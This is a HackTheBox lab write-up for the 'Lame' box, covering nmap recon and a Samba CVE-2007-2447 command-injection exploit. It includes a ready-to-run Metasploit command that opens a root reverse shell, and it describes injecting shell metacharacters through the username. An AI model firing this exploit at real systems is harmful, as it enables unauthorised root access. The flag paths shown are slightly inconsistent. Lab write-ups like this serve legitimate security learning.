---
title: "HTB: Lame"
date: 2026-12-01T23:36:35+07:00
draft: false
author: "pawutj"
categories: ["HackTheBox"]
tags: ["linux", "nmap", "samba", "cve-2007-2447", "easy"]
cover:
  image: ""
  alt: "HTB Lame"
  caption: "HackTheBox - Lame"
---

{{< boxinfo platform="HackTheBox" os="Linux" difficulty="Easy" ip="10.10.10.3" points="20" release="2017-03-14" >}}

## Overview

Lame is one of the first retired machines on HackTheBox and a classic starting point for anyone learning
the basics of enumeration and exploitation. The box is running an old Samba version vulnerable to a
pre-authentication remote command execution bug, which gives a root shell directly — no separate privilege
escalation step is needed here, making it a good first example of how a full writeup is structured.

## Recon

### nmap

```bash
nmap -sC -sV -oA scans/initial 10.10.10.3
```

```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
139/tcp open  netbios-ssn Samba smbd 3.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
```

### Enumeration

Four services stand out: FTP (vsftpd 2.3.4), SSH, and Samba on 139/445. The Samba version,
`3.0.20-Debian`, is the interesting one — this version is affected by
[CVE-2007-2447](https://nvd.nist.gov/vuln/detail/CVE-2007-2447), a username map script command
injection vulnerability that allows unauthenticated remote code execution.

```bash
smbclient -L //10.10.10.3 -N
```

Anonymous FTP login is also allowed but doesn't lead anywhere useful on its own — the Samba
vulnerability is the intended path.

## Foothold

The `usermap_script` Metasploit module (or an equivalent manual exploit) sends a crafted
username containing shell metacharacters through the Samba username-map-script feature, which
gets executed by the server as `root`.

```bash
msfconsole -q -x "use exploit/multi/samba/usermap_script; \
  set RHOSTS 10.10.10.3; set LHOST tun0; run"
```

Because the vulnerable code path runs as the `root` user, the resulting shell is already root —
there's no separate user flag to find before this one.

{{< spoiler title="User Flag" >}}
```text
cat /root/user.txt
```
{{< /spoiler >}}

## Privilege Escalation

Not applicable — the Samba exploit lands directly as `root`, so there is no privilege escalation
step on this box. This is part of what makes Lame a good "easy" rated introductory machine.

{{< spoiler title="Root Flag" >}}
```text
cat /root/root.txt
```
{{< /spoiler >}}

## Lessons Learned

- Always check service versions against known CVEs during enumeration — an exact version string
  (`3.0.20-Debian`) was enough to identify the vulnerability here.
- Not every box separates "foothold" and "privesc" — sometimes the initial exploit already grants
  the highest privilege available.
- Anonymous FTP/SMB access is worth checking early, even when it doesn't end up being the
  intended path.
